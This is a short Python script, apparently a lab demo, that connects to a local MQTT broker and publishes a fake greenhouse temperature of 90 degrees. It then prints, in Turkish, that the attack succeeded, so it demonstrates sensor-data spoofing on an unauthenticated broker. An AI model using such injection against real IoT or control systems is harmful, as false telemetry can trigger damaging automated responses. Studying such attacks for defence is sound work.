import paho.mqtt.client as mqtt

broker = "localhost"
port = 1883
topic = "sera/sicaklik"

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect(broker, port)

sahte_veri = "90"
client.publish(topic, sahte_veri)
print(f"saldiri basarili: {sahte_veri} c sahte verisi gonderildi!")

client.disconnect()